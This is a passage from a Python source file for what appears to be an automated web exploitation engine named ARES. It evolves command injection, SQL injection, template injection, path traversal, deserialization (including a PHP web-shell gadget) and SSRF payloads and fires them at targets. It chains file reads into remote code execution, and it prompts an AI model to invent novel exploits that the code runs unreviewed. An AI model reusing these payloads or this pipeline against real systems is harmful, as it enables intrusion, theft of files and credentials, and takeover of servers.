        self._mutation_counts[mutation_name] = self._mutation_counts.get(mutation_name, 0) + 1

    def _mutate(self, parent: MutatedPayload, vuln_type: str = 'cmdi') -> MutatedPayload:
        """Apply an adaptively-selected mutation to create a new payload."""
        dna = parent.dna
        op = self._pick_mutation_op(vuln_type)
        mutation_name = op

        # ══════════════════════════════════════
        #  UNIVERSAL MUTATIONS
        # ══════════════════════════════════════
        if op == 'encode_url':
            dna = urllib.parse.quote(dna)
        elif op == 'encode_double':
            dna = urllib.parse.quote(urllib.parse.quote(dna))
        elif op == 'encode_hex':
            dna = ''.join(f'\\x{ord(c):02x}' for c in dna[:10]) + dna[10:]
        elif op == 'encode_unicode':
            replacements = {'/': '\uff0f', '.': '\uff0e', ';': '\uff1b', "'": '\uff07'}
            for old, new in replacements.items():
                if old in dna and random.random() < 0.5:
                    dna = dna.replace(old, new, 1)
                    break
        elif op == 'encode_base64':
            dna = f'echo {base64.b64encode(dna.encode()).decode()} | base64 -d | sh'
        elif op == 'null_byte':
            pos = random.randint(0, max(1, len(dna) - 1))
            dna = dna[:pos] + '%00' + dna[pos:]
        elif op == 'case_swap':
            dna = ''.join(c.swapcase() if c.isalpha() and random.random() < 0.3 else c for c in dna)
        elif op == 'newline_variant':
            variants = ['%0a', '%0d%0a', '\n', '\r\n', '%e5%98%8a%e5%98%8d']
            dna = random.choice(variants) + dna
        elif op == 'concat_break':
            if len(dna) > 2:
                pos = random.randint(1, len(dna) - 1)
                methods = [f"{dna[:pos]}''{dna[pos:]}", f"{dna[:pos]}\\\n{dna[pos:]}",
                           f'{dna[:pos]}""{dna[pos:]}']
                dna = random.choice(methods)
        elif op == 'polyglot':
            extras = ["'{{7*7}}", "{{config}}'OR'1'='1", "../{{7*7}}",
                      "';system('id');//", '{{constructor.constructor("return this")()}}']
            dna = dna + random.choice(extras)

        # ══════════════════════════════════════
        #  COMMAND INJECTION MUTATIONS
        # ══════════════════════════════════════
        elif op == 'separator_swap':
            swaps = {';': random.choice(['%0a', '||', '&&', '\n', '%0d%0a']),
                     '|': random.choice([';', '%0a', '&&', '\n']),
                     '&&': random.choice([';', '|', '%0a', '\n'])}
            for old, new in swaps.items():
                if old in dna:
                    dna = dna.replace(old, new, 1)
                    break
        elif op == 'ifs_inject':
            dna = dna.replace(' ', random.choice(['${IFS}', '$IFS', '${IFS%%a}', '\t', '<']), 1)
        elif op == 'wrapper_add':
            wrappers = [
                f"python3 -c \"__import__('os').system('{dna}')\"",
                f"perl -e 'system(\"{dna}\")'",
                f"awk 'BEGIN{{system(\"{dna}\")}}'",
                f"find / -name id -exec {{}} \\;",
                f"xargs -I% sh -c '{dna}'<<<''",
                f"env X='{dna}' sh -c '$X'",
            ]
            dna = random.choice(wrappers)
        elif op == 'glob_replace':
            replacements = {'id': '/bin/i?', 'cat': '/bin/c??', 'ls': '/bin/l?',
                           'whoami': '/usr/bin/whoam?', 'uname': '/bin/unam?'}
            for old, new in replacements.items():
                if old in dna:
                    dna = dna.replace(old, new, 1)
                    break
        elif op == 'cmdi_env_var':
            # Use environment variables to reconstruct commands
            envs = ['${PATH%%:*}/../bin/id', '${HOME%%/*}bin/id',
                    'eval $(echo aWQ= | base64 -d)', '/???/i?']
            dna = random.choice(envs)
        elif op == 'cmdi_brace_expand':
            dna = dna.replace('id', '{i,}d', 1) if 'id' in dna else '{i,}d'
        elif op == 'cmdi_tab_inject':
            dna = dna.replace(' ', '\t', 1)
        elif op == 'cmdi_wildcard':
            # Wildcard-based command execution
            wilds = ['/???/??', '/???/i[d]', '/b[i]n/id', '/bin/i$()d']
            dna = random.choice(wilds)
        elif op == 'cmdi_heredoc':
            dna = f"sh<<EOF\n{dna}\nEOF"
        elif op == 'cmdi_proc_subst':
            dna = f"sh <(echo '{dna}')"

        # ══════════════════════════════════════
        #  SQL INJECTION MUTATIONS
        # ══════════════════════════════════════
        elif op == 'sqli_comment_vary':
            comments = ['--', '#', '-- -', '/*', '--+', '/*!']
            if '--' in dna:
                dna = dna.replace('--', random.choice(comments), 1)
            else:
                dna = dna + random.choice(comments)
        elif op == 'sqli_case_mix':
            keywords = ['SELECT', 'UNION', 'FROM', 'WHERE', 'AND', 'OR', 'ORDER', 'GROUP']
            for kw in keywords:
                if kw.lower() in dna.lower():
                    mixed = ''.join(c.upper() if random.random() > 0.5 else c.lower() for c in kw)
                    dna = re.sub(kw, mixed, dna, flags=re.IGNORECASE, count=1)
                    break
        elif op == 'sqli_space_bypass':
            space_bypasses = ['/**/', '%09', '%0a', '%0b', '%0c', '%0d', '%a0', '+', '/**//**/']
            dna = dna.replace(' ', random.choice(space_bypasses), random.randint(1, 3))
        elif op == 'sqli_union_null':
            # Vary NULL count for UNION injection
            null_counts = [1, 2, 3, 4, 5, 6, 7, 8, 10, 12]
            n = random.choice(null_counts)
            nulls = ','.join(['NULL'] * n)
            dna = f"' UNION SELECT {nulls}--"
        elif op == 'sqli_nested':
            dna = f"' AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT(({dna}),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--"
        elif op == 'sqli_hex_encode':
            if 'admin' in dna:
                dna = dna.replace('admin', '0x61646d696e')
        elif op == 'sqli_time_vary':
            delays = ['SLEEP(3)', 'SLEEP(5)', "BENCHMARK(10000000,SHA1('test'))",
                      "WAITFOR DELAY '0:0:5'", "pg_sleep(5)"]
            dna = f"' AND {random.choice(delays)}--"
        elif op == 'sqli_stacked':
            dna = f"'; {dna}; --" if not dna.startswith("';") else dna
        elif op == 'sqli_error_based':
            dna = "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version()),0x7e))--"

        # ══════════════════════════════════════
        #  SSTI MUTATIONS
        # ══════════════════════════════════════
        elif op == 'ssti_class_traverse':
            traversals = [
                "{{''.__class__.__mro__[1].__subclasses__()[%d]('id',shell=True,stdout=-1).communicate()[0]}}" % random.randint(200, 350),
                "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
                "{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}",
                "{{lipsum.__globals__['os'].popen('id').read()}}",
                "{{cycler.__init__.__globals__.os.popen('id').read()}}",
            ]
            dna = random.choice(traversals)
        elif op == 'ssti_filter_bypass':
            # Bypass common Jinja2 filters
            bypasses = [
                "{{request|attr('application')|attr('__globals__')|attr('__getitem__')('__builtins__')|attr('__getitem__')('__import__')('os')|attr('popen')('id')|attr('read')()}}",
                "{%set x=lipsum|attr('__globals__')%}{{x['os'].popen('id').read()}}",
            ]
            dna = random.choice(bypasses)
        elif op == 'ssti_attr_swap':
            # Use Jinja2 attr() filter
            if '__class__' in dna:
                dna = dna.replace('.__class__', "|attr('__class__')", 1)
            elif '__init__' in dna:
                dna = dna.replace('.__init__', "|attr('__init__')", 1)
        elif op == 'ssti_engine_switch':
            # Try different template engines
            engines = [
                '${7*7}',  # Java EL
                "#{7*7}",  # Ruby ERB
                "<%= 7*7 %>",  # ERB
                "{{= 7*7}}",  # Mustache
                "{php}echo system('id');{/php}",  # Smarty
                "${T(java.lang.Runtime).getRuntime().exec('id')}",  # Spring SpEL
            ]
            dna = random.choice(engines)
        elif op == 'ssti_concat':
            if 'os' in dna:
                dna = dna.replace("'os'", "'o'+'s'", 1)
        elif op == 'ssti_hex_chars':
            if 'popen' in dna:
                dna = dna.replace('popen', "\\x70\\x6f\\x70\\x65\\x6e", 1)

        # ══════════════════════════════════════
        #  PATH TRAVERSAL MUTATIONS
        # ══════════════════════════════════════
        elif op == 'path_double_encode':
            dna = dna.replace('../', '..%252f').replace('..\\', '..%255c')
        elif op == 'path_null_byte':
            dna = dna + '%00'
        elif op == 'path_wrapper_switch':
            wrappers = ['php://filter/convert.base64-encode/resource=',
                        'php://input', 'data://text/plain;base64,',
                        'expect://', 'phar://uploads/', 'zip://uploads/']
            dna = random.choice(wrappers) + dna.split('/')[-1] if '/' in dna else dna
        elif op == 'path_utf8_overlong':
            dna = dna.replace('../', '%c0%ae%c0%ae/')
        elif op == 'path_backslash':
            dna = dna.replace('/', '\\')
        elif op == 'path_encoding_mix':
            dna = dna.replace('../', random.choice(['..%2f', '%2e%2e/', '..%5c', '%2e%2e%5c']))

        # ══════════════════════════════════════
        #  DESERIALIZATION MUTATIONS
        # ══════════════════════════════════════
        elif op == 'deser_gadget_swap':
            gadgets = [
                'O:14:"SystemCommand":1:{s:7:"command";s:2:"id";}',
                'O:10:"FileWriter":2:{s:4:"path";s:18:"/var/www/html/s.php";s:4:"data";s:29:"<?php system($_GET[\'c\']); ?>";}',
                'O:7:"Archive":1:{s:8:"filename";s:11:"/etc/passwd";}',
            ]
            dna = random.choice(gadgets)
        elif op == 'deser_prop_inject':
            if 'O:' in dna:
                dna = dna.replace(':0:{', ':1:{s:4:"role";s:5:"admin";}')
        elif op == 'deser_chain_extend':
            dna = f'a:2:{{i:0;{dna}i:1;s:2:"id";}}'
        elif op == 'deser_base64_wrap':
            dna = base64.b64encode(dna.encode()).decode()
        elif op == 'deser_type_juggle':
            dna = '{"role": true, "admin": 1, "is_admin": "1"}'

        # ══════════════════════════════════════
        #  SSRF MUTATIONS
        # ══════════════════════════════════════
        elif op == 'ssrf_ip_format':
            formats = ['http://0x7f000001/', 'http://2130706433/',
                       'http://0177.0.0.1/', 'http://[::1]/',
                       'http://127.1/', 'http://127.0.0.1.nip.io/']
            dna = random.choice(formats)
        elif op == 'ssrf_protocol_swap':
            protos = ['gopher://', 'dict://', 'file://', 'ftp://', 'tftp://']
            dna = random.choice(protos) + '127.0.0.1/'
        elif op == 'ssrf_redirect':
            dna = 'http://httpbin.org/redirect-to?url=http://169.254.169.254/latest/meta-data/'
        elif op == 'ssrf_dns_rebind':
            dna = 'http://1.2.3.4.1time.169.254.169.254.1time.repeat.rebind.network/'
        elif op == 'ssrf_url_fragment':
            dna = 'http://evil.com@127.0.0.1/'

        child = MutatedPayload(
            dna=dna,
            parent=parent.parent,
            mutations=parent.mutations + [mutation_name],
            generation=parent.generation + 1,
        )
        return child

    def _crossover(self, p1: MutatedPayload, p2: MutatedPayload, gen: int) -> MutatedPayload:
        """Breed two payloads by combining their DNA."""
        if len(p1.dna) > 2 and len(p2.dna) > 2:
            split1 = random.randint(1, len(p1.dna) - 1)
            split2 = random.randint(1, len(p2.dna) - 1)
            dna = p1.dna[:split1] + p2.dna[split2:]
        else:
            dna = p1.dna

        return MutatedPayload(
            dna=dna,
            parent=f'{p1.parent}+{p2.parent}',
            mutations=p1.mutations + ['crossover'] + p2.mutations,
            generation=gen,
        )

    # ═══════════════════════════════════════════════════════════
    #  FULL HUNT — Run the complete zero-day discovery pipeline
    # ═══════════════════════════════════════════════════════════

    async def hunt(self, endpoints: dict = None, max_rounds: int = 3) -> list[ZeroDayResult]:
        """Run the FULL zero-day discovery pipeline — punch through no matter what.

        1. Crawl target if no endpoints provided
        2. Probe target behavior (behavioral fingerprinting)
        3. Predict vulnerabilities (rule-based + ML model)
        4. Evolve exploits (genetic algorithm with adaptive mutations)
        5. Chain exploits (LFI→source→inject for multi-stage RCE)
        6. AI novel creation (Claude invents new attack vectors)
        7. If nothing worked, escalate: more generations, wider search
        """
        start = time.time()

        print(f'\n\033[91m{"="*60}\033[0m', flush=True)
        print(f'\033[91m  ARES ZERO-DAY DISCOVERY ENGINE v2.0\033[0m', flush=True)
        print(f'\033[91m  Target: {self.target}:{self.port}\033[0m', flush=True)
        print(f'\033[91m  Mode: SURGICAL PRECISION\033[0m', flush=True)
        print(f'\033[91m{"="*60}\033[0m\n', flush=True)

        # Crawl if no endpoints given
        if not endpoints:
            self._log('CRAWLING target...', '96')
            from scripts.autonomous_attack import crawl
            endpoints = await crawl(self.target, self.port)
            for ep, info in endpoints.items():
                self._log(f'  [{info.get("status", "?")}] {ep}', '92')

        # ── TARGET INTELLIGENCE PROFILE ──
        # Understand the stack BEFORE probing so we only send relevant payloads
        try:
            from engine.target_intelligence import TargetIntelligenceEngine
            tip_engine = TargetIntelligenceEngine(self.target, self.port)
            self._tip = await tip_engine.build_tip(endpoints)
            # Inject TIP payloads into the seed pool
            if self._tip.targeted_payloads:
                self._log(f'  TIP: {len(self._tip.targeted_payloads)} precision payloads loaded', '95')
                # Add Claude's targeted payloads as high-priority seeds
                self._tip_seeds = [p['payload'] for p in self._tip.targeted_payloads]
                self._tip_vuln = self._tip.vuln_predictions[0] if self._tip.vuln_predictions else {}
            else:
                self._tip_seeds = []
                self._tip_vuln = {}
        except Exception as e:
            self._log(f'  TIP error: {str(e)[:60]} — falling back to full scan', '93')
            self._tip = None
            self._tip_seeds = []
            self._tip_vuln = {}

        for round_num in range(max_rounds):
            if round_num > 0:
                self._log(f'\n{"="*50}', '91')
                self._log(f'  ESCALATION ROUND {round_num + 1}/{max_rounds}', '91')
                self._log(f'{"="*50}', '91')

            # Phase 1: Probe
            probes = await self.probe_target(endpoints)
            self._log(f'Completed {len(probes)} probes', '90')

            # Phase 2: Predict
            predictions = await self.predict_vulnerabilities()
            self._log(f'{len(predictions)} vulnerability predictions', '90')

            # Phase 3: Evolve (genetic algorithm)
            if predictions:
                # Escalate: more generations and bigger population each round
                gens = 15 + (round_num * 10)
                pop = 50 + (round_num * 25)
                population = await self.evolve_exploits(predictions, generations=gens, population_size=pop)
                self._log(f'Evolution complete. {len(self.discoveries)} zero-days found.', '90')

            # If we got RCE, report and continue looking for more
            if any(d.rce for d in self.discoveries):
                self._log(f'  RCE ACHIEVED! Continuing to find more vectors...', '92')

            # Phase 4: Multi-stage exploit chaining
            if predictions:
                chain_results = await self.chain_exploits(predictions)
                if chain_results:
                    self._log(f'  Chain exploits found: {len(chain_results)}', '92')

            # Phase 5: AI novel exploit creation (last resort)
            if not any(d.rce for d in self.discoveries):
                self._log('  Standard exploits failed. Engaging AI exploit creator...', '95')
                novel_results = await self.create_novel_exploits(endpoints, predictions)
                if novel_results:
                    self._log(f'  Novel exploits found: {len(novel_results)}', '92')

            # If we found something this round, we can stop escalating
            if self.discoveries:
                break

        elapsed = time.time() - start

        print(f'\n\033[91m{"="*60}\033[0m', flush=True)
        if self.discoveries:
            rce_count = sum(1 for d in self.discoveries if d.rce)
            print(f'\033[92m  ZERO-DAY EXPLOITS DISCOVERED: {len(self.discoveries)} ({rce_count} RCE)\033[0m', flush=True)
            for d in self.discoveries:
                icon = '🔥' if d.rce else '📄'
                print(f'\033[92m  {icon} {d.vuln_type}: {d.payload[:60]}\033[0m', flush=True)
                print(f'\033[92m     Endpoint: {d.endpoint}?{d.param}=\033[0m', flush=True)
                print(f'\033[92m     Mutations: {" → ".join(d.mutations_from_parent[:5])}\033[0m', flush=True)
                print(f'\033[92m     Parent: {d.parent_payload[:40]}\033[0m', flush=True)
        else:
            print(f'\033[93m  No zero-days discovered after {max_rounds} rounds\033[0m', flush=True)
            print(f'\033[93m  Target may be genuinely well-patched\033[0m', flush=True)
        print(f'  Duration: {elapsed:.1f}s | Probes: {len(self.probes)} | '
              f'Predictions: {len(self.predictions)} | Rounds: {round_num + 1}', flush=True)
        print(f'  DB: {len(self.discoveries)} discoveries recorded', flush=True)
        print(f'\033[91m{"="*60}\033[0m\n', flush=True)

        return self.discoveries

    # ═══════════════════════════════════════════════════════════
    #  MULTI-STAGE EXPLOIT CHAINING
    #  Chain exploits: LFI → source read → find injectable → RCE
    # ═══════════════════════════════════════════════════════════

    async def chain_exploits(self, predictions: list[Prediction]) -> list[ZeroDayResult]:
        """Attempt multi-stage exploit chains for deeper exploitation.

        Stage 1: Use file read (LFI/SSTI) to grab source code
        Stage 2: Analyze source for injectable params/functions
        Stage 3: Target those specific injection points for RCE
        """
        self._log('CHAINING exploits (multi-stage)...', '91')
        chains_found = []

        # Stage 1: Try to read source files via LFI or SSTI
        source_files = {}
        lfi_preds = [p for p in predictions if p.vuln_type in ('path', 'lfi') and p.confidence > 0.2]
        file_targets = [
            'index.php', 'config.php', 'app.py', 'server.js', 'package.json',
            'web.xml', '.env', 'wp-config.php', 'settings.py', 'application.yml',
            '/etc/passwd', '/proc/self/environ', '/proc/self/cmdline',
        ]

        for pred in lfi_preds[:3]:
            for target_file in file_targets:
                payloads = [
                    f'../../../{target_file}',
                    f'....//....//....//....//..../{target_file}',
                    f'php://filter/convert.base64-encode/resource={target_file}',
                    f'..%252f..%252f..%252f{target_file}',
                ]
                for payload in payloads:
                    enc = urllib.parse.quote(payload)
                    sep = '&' if '?' in pred.endpoint else '?'
                    url = f'{pred.endpoint}{sep}{pred.param}={enc}'
                    st, body, _ = await self._fetch(url)

                    # Check if we got source code
                    if st == 200 and len(body) > 100:
                        # Decode base64 if php://filter was used
                        if 'base64' in payload and body.strip().replace('\n', '').replace(' ', '').replace('\r', ''):
                            try:
                                decoded = base64.b64decode(body.strip()).decode('utf-8', errors='replace')
                                if len(decoded) > 50:
                                    body = decoded
                            except:
                                pass

                        # Check for source code indicators
                        code_indicators = ['<?php', 'import ', 'require(', 'function ',
                                          'class ', 'def ', 'const ', 'var ', 'System.',
                                          'exec(', 'shell_exec(', 'system(', 'eval(']
                        if any(ind in body for ind in code_indicators):
                            source_files[target_file] = body
                            self._log(f'  📄 SOURCE READ: {target_file} ({len(body)}b)', '92')

                            # Record as discovery
                            self.db.record_discovery(
                                target=self.target, port=self.port,
                                endpoint=pred.endpoint, param=pred.param,
                                payload=payload, vuln_type='lfi',
                                rce=False, fitness=0.9,
                                notes=f'Source code read: {target_file}',
                            )
                            break

                        # Check /etc/passwd for user enum
                        if 'root:' in body and '/bin/' in body:
                            source_files[target_file] = body
                            self._log(f'  📄 FILE READ: {target_file}', '92')
                            break

        if not source_files:
            self._log('  No source files readable, skipping chain', '90')
            return chains_found

        # Stage 2: Analyze source code for injection points
        self._log(f'  Analyzing {len(source_files)} source files for injection points...', '95')
        injection_points = []

        for filename, source in source_files.items():
            # Find dangerous function calls with user input
            dangerous_patterns = [
                (r'(?:system|exec|shell_exec|passthru|popen)\s*\(\s*[\$_]', 'cmdi'),
                (r'(?:eval|assert|preg_replace.*?/e)\s*\(\s*[\$_]', 'rce'),
                (r'(?:include|require|include_once|require_once)\s*\(\s*[\$_]', 'lfi'),
                (r'(?:unserialize|yaml\.load|pickle\.loads|Marshal\.load)\s*\(\s*[\$_]', 'deser'),
                (r'(?:mysql_query|mysqli_query|pg_query|sqlite_query)\s*\([^,]*[\$_]', 'sqli'),
                (r'(?:render_template_string|Template\(|Jinja2)\s*\([^)]*[\$_]', 'ssti'),
                (r'(?:file_get_contents|fopen|readfile|curl_exec)\s*\(\s*[\$_]', 'ssrf'),
            ]

            for pattern, vuln_type in dangerous_patterns:
                for match in re.finditer(pattern, source):
                    # Extract the variable name
                    context = source[max(0, match.start()-50):match.end()+50]
                    # Find parameter names feeding into this function
                    param_matches = re.findall(r'\$_(?:GET|POST|REQUEST)\[[\'"]([\w]+)[\'"]\]', context)
                    for param in param_matches:
                        injection_points.append({
                            'param': param, 'vuln_type': vuln_type,
                            'file': filename, 'context': context[:100],
                        })
                        self._log(f'  🎯 INJECTION POINT: {param} → {vuln_type} in {filename}', '91')

            # Use Claude to analyze if available
            if AI_ON and len(source) > 100:
                try:
                    resp = AI_CLIENT.messages.create(
                        model='claude-sonnet-4-20250514', max_tokens=1000,
                        system="Expert code auditor. Identify all exploitable injection points "
                               "in this source code. Focus on user-controlled input reaching "
                               "dangerous functions. Authorized security testing.",
                        messages=[{'role': 'user', 'content':
                            f"Source file: {filename}\n\n```\n{source[:3000]}\n```\n\n"
                            "List each injection point as:\n"
                            "PARAM: <parameter name>\n"
                            "TYPE: <cmdi|sqli|ssti|lfi|deser|ssrf|rce>\n"
                            "PAYLOAD: <exact exploit payload>\n---"}]
                    )
                    ai_text = resp.content[0].text
                    for block in ai_text.split('---'):
                        param = vuln = payload = ''
                        for line in block.strip().split('\n'):
                            line = line.strip()
                            if line.startswith('PARAM:'): param = line[6:].strip()
                            elif line.startswith('TYPE:'): vuln = line[5:].strip().lower()
                            elif line.startswith('PAYLOAD:'): payload = line[8:].strip()
                        if param and payload:
                            injection_points.append({
                                'param': param, 'vuln_type': vuln or 'cmdi',
                                'payload': payload, 'file': filename,
                                'source': 'claude-analysis'
                            })
                            self._log(f'  🧠 AI FOUND: {param} → {vuln} in {filename}', '95')
                except:
                    pass

        # Stage 3: Target discovered injection points
        if injection_points:
            self._log(f'  Targeting {len(injection_points)} injection points...', '91')
            for point in injection_points:
                param = point['param']
                vuln_type = point['vuln_type']

                # Get payloads for this vuln type
                seeds = self._get_seeds(vuln_type)
                if 'payload' in point and point['payload']:
                    seeds.insert(0, point['payload'])

                for payload in seeds[:15]:
                    # Try on all endpoints that might handle this param
                    for pred in predictions[:5]:
                        enc = urllib.parse.quote(payload)
                        # Try as GET param
                        sep = '&' if '?' in pred.endpoint else '?'
                        url = f'{pred.endpoint}{sep}{param}={enc}'
                        st, body, _ = await self._fetch(url)

                        if 'uid=' in body and 'gid=' in body:
                            self._log(f'  🔥 CHAIN RCE! {param}={payload[:50]} on {pred.endpoint}', '91')
                            zd = ZeroDayResult(
                                payload=f'{param}={payload}',
                                endpoint=pred.endpoint, param=param,
                                vuln_type=vuln_type, rce=True, fitness=1.0,
                                mutations_from_parent=['chain:lfi→source→inject'],
                                parent_payload=f'Source read from {point["file"]}',
                                generation=0, discovery_time=time.time(),
                            )
                            chains_found.append(zd)
                            self.discoveries.append(zd)
                            self.db.record_discovery(
                                target=self.target, port=self.port,
                                endpoint=pred.endpoint, param=param,
                                payload=payload, vuln_type=vuln_type,
                                rce=True, fitness=1.0,
                                notes=f'Multi-stage chain: LFI({point["file"]})→source analysis→{vuln_type}',
                            )
                            break

                        # Try as POST
                        post_body = f'{param}={enc}'
                        st, body, _ = await self._fetch(
                            pred.endpoint, method='POST', body=post_body,
                            headers={'Content-Type': 'application/x-www-form-urlencoded'})
                        if 'uid=' in body and 'gid=' in body:
                            self._log(f'  🔥 CHAIN RCE (POST)! {param}={payload[:50]}', '91')
                            zd = ZeroDayResult(
                                payload=f'POST:{param}={payload}',
                                endpoint=pred.endpoint, param=param,
                                vuln_type=vuln_type, rce=True, fitness=1.0,
                                mutations_from_parent=['chain:lfi→source→post_inject'],
                                parent_payload=f'Source read from {point["file"]}',
                                generation=0, discovery_time=time.time(),
                            )
                            chains_found.append(zd)
                            self.discoveries.append(zd)
                            self.db.record_discovery(
                                target=self.target, port=self.port,
                                endpoint=pred.endpoint, param=f'POST:{param}',
                                payload=payload, vuln_type=vuln_type,
                                rce=True, fitness=1.0,
                                notes=f'Multi-stage chain: LFI({point["file"]})→source→POST {vuln_type}',
                            )
                            break

        self._log(f'  Chain results: {len(chains_found)} RCE via exploit chains', '92' if chains_found else '90')
        return chains_found

    # ═══════════════════════════════════════════════════════════
    #  AUTONOMOUS EXPLOIT CREATOR
    #  When all known techniques fail, create new ones from scratch
    # ═══════════════════════════════════════════════════════════

    async def create_novel_exploits(self, endpoints: dict, predictions: list[Prediction]) -> list[ZeroDayResult]:
        """When standard exploits fail, use AI to invent new attack vectors.

        This is the last resort — it analyzes everything we know about the target
        and asks Claude to reason about novel attack paths that don't exist in any
        exploit database.
        """
        if not AI_ON:
            self._log('  AI not available for novel exploit creation', '93')
            return []

        self._log('CREATING novel exploits from scratch...', '91')
        novel_discoveries = []

        # Gather all intelligence
        probe_summary = {}
        for probe in self.probes:
            key = f'{probe.endpoint}?{probe.param}'
            if key not in probe_summary:
                probe_summary[key] = {
                    'endpoint': probe.endpoint, 'param': probe.param,
                    'statuses': set(), 'reflected': False, 'blocked': False,
                    'errors': [], 'body_samples': [],
                }
            probe_summary[key]['statuses'].add(probe.status)
            if probe.reflected: probe_summary[key]['reflected'] = True
            if probe.blocked: probe_summary[key]['blocked'] = True
            if probe.error: probe_summary[key]['errors'].append(probe.payload[:30])
            if probe.body and len(probe_summary[key]['body_samples']) < 3:
                probe_summary[key]['body_samples'].append(probe.body[:150])

        # Build comprehensive target profile
        target_profile = f"Target: {self.target}:{self.port}\n\n"
        target_profile += "Endpoints and probe results:\n"
        for key, info in list(probe_summary.items())[:15]:
            target_profile += (
                f"  {key}: statuses={list(info['statuses'])} "
                f"reflected={info['reflected']} blocked={info['blocked']}\n"
            )
            if info['errors']:
                target_profile += f"    Errors on: {info['errors'][:3]}\n"
            if info['body_samples']:
                target_profile += f"    Response: {info['body_samples'][0][:100]}\n"

        target_profile += f"\nPredictions (failed to exploit so far):\n"
        for pred in predictions[:10]:
            target_profile += f"  [{pred.confidence:.0%}] {pred.vuln_type} on {pred.endpoint}?{pred.param}\n"

        target_profile += f"\nEndpoints:\n"
        for ep in list(endpoints.keys())[:20]:
            target_profile += f"  {ep}\n"

        try:
            resp = AI_CLIENT.messages.create(
                model='claude-sonnet-4-20250514', max_tokens=3000,
                system="World-class exploit developer for authorized penetration testing. "
                       "Your job: analyze the target profile and invent NOVEL attack vectors "
                       "that aren't in standard exploit databases. Think about: "
                       "logic flaws, race conditions, parameter manipulation, type confusion, "
                       "HTTP smuggling, verb tampering, header injection, "
                       "encoding differentials, and creative technique combinations. "
                       "These are for authorized security testing on targets we own.",
                messages=[{'role': 'user', 'content':
                    f"{target_profile}\n\n"
                    "Standard exploits have FAILED on this target. Think outside the box.\n\n"
                    "For each novel exploit, provide:\n"
                    "METHOD: GET or POST\n"
                    "URL: full URL path with params\n"
                    "BODY: POST body if applicable\n"
                    "HEADERS: any special headers needed\n"
                    "DESCRIPTION: what this exploits and why it's novel\n"
                    "---\n"
                    "Generate 10 creative, novel exploits. Be specific with payloads."}]
            )

            ai_text = resp.content[0].text
            novel_count = 0

            for block in ai_text.split('---'):
                if 'METHOD:' not in block and 'URL:' not in block:
                    continue

                method = url = body = headers_str = desc = ''
                for line in block.strip().split('\n'):
                    line = line.strip()
                    if line.startswith('METHOD:'): method = line[7:].strip().upper()
                    elif line.startswith('URL:'): url = line[4:].strip()
                    elif line.startswith('BODY:'): body = line[5:].strip()
                    elif line.startswith('HEADERS:'): headers_str = line[8:].strip()
                    elif line.startswith('DESCRIPTION:'): desc = line[12:].strip()

                if not url:
                    continue

                # Parse headers
                extra_headers = {}
                if headers_str:
                    for h in headers_str.split(','):
                        if ':' in h:
                            k, v = h.strip().split(':', 1)
                            extra_headers[k.strip()] = v.strip()

                # Execute the novel exploit
                try:
                    if method == 'POST' and body:
                        if not extra_headers.get('Content-Type'):
                            extra_headers['Content-Type'] = 'application/x-www-form-urlencoded'
                        st, resp_body, _ = await self._fetch(
                            url, method='POST', body=body, headers=extra_headers)
                    else:
                        st, resp_body, _ = await self._fetch(url, headers=extra_headers)

                    # Check for success
                    rce = 'uid=' in resp_body and 'gid=' in resp_body
                    file_read = 'root:' in resp_body and '/bin/' in resp_body
                    data_leak = any(w in resp_body.lower() for w in ['password', 'secret', 'token']) and len(resp_body) > 200

                    fitness = 1.0 if rce else (0.9 if file_read else (0.6 if data_leak else 0.0))

                    if rce or file_read or data_leak:
                        self._log(f'  🔥 NOVEL EXPLOIT {"RCE" if rce else "FILE_READ" if file_read else "DATA_LEAK"}!', '91')
                        self._log(f'     {method} {url}', '92')
                        if body: self._log(f'     Body: {body[:80]}', '92')
                        self._log(f'     {desc[:80]}', '92')

                        # Extract endpoint and param
                        ep = url.split('?')[0]
                        param = 'novel'
                        if '?' in url:
                            params = url.split('?')[1]
                            if '=' in params:
                                param = params.split('=')[0]

                        zd = ZeroDayResult(
                            payload=f'{method} {url}' + (f' BODY:{body}' if body else ''),
                            endpoint=ep, param=param,
                            vuln_type='novel', rce=rce, fitness=fitness,
                            mutations_from_parent=['ai_created_novel'],
                            parent_payload='Claude AI creative generation',
                            generation=0, discovery_time=time.time(),
                        )
                        novel_discoveries.append(zd)
                        self.discoveries.append(zd)
                        self.db.record_discovery(
                            target=self.target, port=self.port,
                            endpoint=ep, param=param,
                            payload=f'{method} {url}' + (f' BODY:{body[:200]}' if body else ''),
                            vuln_type='novel', rce=rce, fitness=fitness,
                            notes=f'AI-created novel exploit: {desc[:200]}',
                        )
                        novel_count += 1

                    # Record in pattern DB regardless (learning data)
                    if self.predictor and fitness > 0:
                        from engine.exploit_trainer import ExploitRecord
                        self.predictor.pattern_db.add(ExploitRecord(
                            edb_id=f'ARES-NOVEL-{int(time.time())}-{novel_count}',
                            title=f'Novel: {desc[:60]}' if desc else f'Novel exploit on {url[:40]}',
                            platform='web',
                            vuln_type='novel',
                            payload_template=f'{method} {url}' + (f' BODY:{body}' if body else ''),
                            technique=desc[:200] if desc else 'AI-generated novel exploit',
                            language='unknown',
                            severity='critical' if rce else 'high',
                        ))

                except Exception as e:
                    self._log(f'  Novel exploit failed: {str(e)[:50]}', '90')

            if self.predictor:
                self.predictor.pattern_db.save()

            self._log(f'  Novel exploits: {novel_count} successful out of {len(ai_text.split("---"))} tried', '92' if novel_count else '93')

        except Exception as e:
            self._log(f'  AI novel exploit error: {str(e)[:80]}', '93')

        return novel_discoveries

    def _save_discoveries(self):
        """Save discovered zero-days to disk AND feed back into exploit pattern model."""
        if self.discoveries:
            data = [d.__dict__ for d in self.discoveries]
            with open(self.data_dir / f'discoveries_{int(time.time())}.json', 'w') as f:
                json.dump(data, f, indent=2)

            # Feed discoveries back into the pattern DB as new training data
            # This is the flywheel: discoveries → patterns → better predictions → more discoveries
            if self.predictor:
                from engine.exploit_trainer import ExploitRecord
                for d in self.discoveries:
                    self.predictor.pattern_db.add(ExploitRecord(
                        edb_id=f'ARES-{int(d.discovery_time)}',
                        title=f'ARES Zero-Day: {d.vuln_type} on {d.endpoint}',
                        platform='web',
                        vuln_type=d.vuln_type,
                        payload_template=d.payload,
                        vulnerable_code_pattern=f'POST form field not whitelisted on {d.endpoint}',
                        technique=f'Discovered via mutation from {d.parent_payload}',
                        language='php',
                    ))
                self.predictor.pattern_db.save()
